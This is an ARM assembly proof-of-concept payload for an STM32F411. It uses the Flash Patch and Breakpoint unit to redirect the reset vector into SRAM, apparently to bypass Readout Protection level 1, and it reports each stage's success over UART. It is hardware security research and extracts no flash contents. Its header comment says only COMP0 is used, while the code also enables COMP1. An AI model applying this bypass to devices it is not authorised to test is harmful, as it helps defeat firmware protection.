/*
 * STM32F4 (F411) — FPB-REDIRECT INVESTIGATION payload V2 (autonomous RDP1 testing)
 *
 * Stage 1: FPB COMP0-only reset-vector remap; PC13 SOLID; init USART1; then loop
 *   forever sending "S1" at 115200. => host STAGE1-DETECT proves stage 1 ran
 *   in-band (no SWD), and lets us tune the stage-1 launch (SRAM must survive).
 * Stage 2: VTOR; init USART1; loop forever sending "RDP1" + blink PC13.
 *   => host STAGE2-DETECT proves the FPB redirect landed in stage 2.
 * Distinct markers ("S1" vs "RDP1") so "stage 1 still running" can't be mistaken
 * for "stage 2 ran".
 *
 * FPB: FP_CTRL=3(EN+KEY), FP_REMAP=0x20 (base 0x20000020), FP_COMP0=0x05 only.
 * Load base 0x20000000, SP 0x20005000.
 */
.syntax unified
.thumb
.cpu cortex-m4

.section .text

.word 0x20005000          /* SP */
.word nop_sled + 1        /* reset -> sled */

nop_sled:
.rept 252
    nop
.endr

/* ===== STAGE 1 ===== */
stage1_start:
    ldr r0, =0xB1B1B1B1
    ldr r1, =0x2000FF00
    str r0, [r1]
    ldr r0, =stage2_start + 1     /* PC(0x04) -> COMP0 remap slot base+0 = 0x20000020 */
    ldr r1, =0x20000020
    str r0, [r1]
    ldr r0, =0x20005000           /* SP(0x00) -> COMP1 remap slot base+4 = 0x20000024 */
    ldr r1, =0x20000024
    str r0, [r1]
    ldr r0, =0xE0002000           /* FPB: COMP0(0x04)+COMP1(0x00) => boot does ZERO flash reads */
    movs r1, #3
    str r1, [r0, #0]
    movs r1, #0x20
    str r1, [r0, #4]
    movs r1, #0x05                /* FP_COMP0: EN + match reset-vector PC @0x04 */
    str r1, [r0, #8]
    movs r1, #0x01                /* FP_COMP1: EN + match SP @0x00 */
    str r1, [r0, #0x0C]
    bl usart_init                 /* r4 = USART1 base; PC13 output */
    ldr r5, =0x40020818           /* GPIOC_BSRR */
    ldr r1, =(1 << 29)            /* PC13 low -> LED solid ON */
    str r1, [r5]
s1_loop:
    movs r0, #0x53                /* 'S' */
    bl uart_send_byte
    movs r0, #0x31                /* '1' */
    bl uart_send_byte
    ldr r2, =120000
1:  subs r2, #1
    bne 1b
    b s1_loop

/* ===== STAGE 2 ===== */
.align 2
stage2_start:
    ldr sp, =0x20005000
    cpsid i
    ldr r0, =0xE000ED08           /* VTOR -> SRAM */
    ldr r1, =0x20000000
    str r1, [r0]
    ldr r0, =0xB2B2B2B2
    ldr r1, =0x2000FF04
    str r0, [r1]
    bl usart_init
    ldr r5, =0x40020818           /* GPIOC_BSRR */
s2_loop:
    ldr r1, =(1 << 29)           /* LED on */
    str r1, [r5]
    movs r0, #0x52               /* 'R' */
    bl uart_send_byte
    movs r0, #0x44               /* 'D' */
    bl uart_send_byte
    movs r0, #0x50               /* 'P' */
    bl uart_send_byte
    movs r0, #0x31               /* '1' */
    bl uart_send_byte
    ldr r2, =400000
2:  subs r2, #1
    bne 2b
    ldr r1, =(1 << 13)           /* LED off */
    str r1, [r5]
    ldr r2, =400000
3:  subs r2, #1
    bne 3b
    b s2_loop

/* ===== USART1 init: GPIOA PA9 AF7 TX + GPIOC PC13 out; r4 = USART1 base ===== */
usart_init:
    ldr r0, =0x40023830          /* RCC_AHB1ENR: GPIOA + GPIOC */
    ldr r1, [r0]
    orr r1, r1, #0x1
    orr r1, r1, #0x4
    str r1, [r0]
    ldr r0, =0x40023844          /* RCC_APB2ENR: USART1 */
    ldr r1, [r0]
    orr r1, r1, #0x10
    str r1, [r0]
    movs r3, #2000
4:  subs r3, #1
    bne 4b
    ldr r0, =0x40020000          /* GPIOA_MODER: PA9 = AF */
    ldr r1, [r0]
    bic r1, r1, #(0x3 << 18)
    orr r1, r1, #(0x2 << 18)
    str r1, [r0]
    ldr r0, =0x40020024          /* GPIOA_AFRH: PA9 = AF7 */
    ldr r1, [r0]
    bic r1, r1, #(0xF << 4)
    orr r1, r1, #(0x7 << 4)
    str r1, [r0]
    ldr r0, =0x40020800          /* GPIOC_MODER: PC13 = output */
    ldr r1, [r0]
    bic r1, r1, #(0x3 << 26)
    orr r1, r1, #(0x1 << 26)
    str r1, [r0]
    ldr r0, =0x40011008          /* USART1_BRR = 0x8B (115200@16MHz) */
    movs r1, #0x8B
    str r1, [r0]
    ldr r0, =0x4001100C          /* USART1_CR1 = UE|TE */
    movw r1, #0x2008
    str r1, [r0]
    ldr r4, =0x40011000
    bx lr

/* r4 = USART1 base; clobbers r0-r2 */
uart_send_byte:
    and r0, r0, #0xFF
    ldr r2, =200000
5:  ldr r1, [r4]
    tst r1, #0x80                /* TXE */
    bne 6f
    subs r2, #1
    bne 5b
6:  str r0, [r4, #4]
    bx lr

.pool
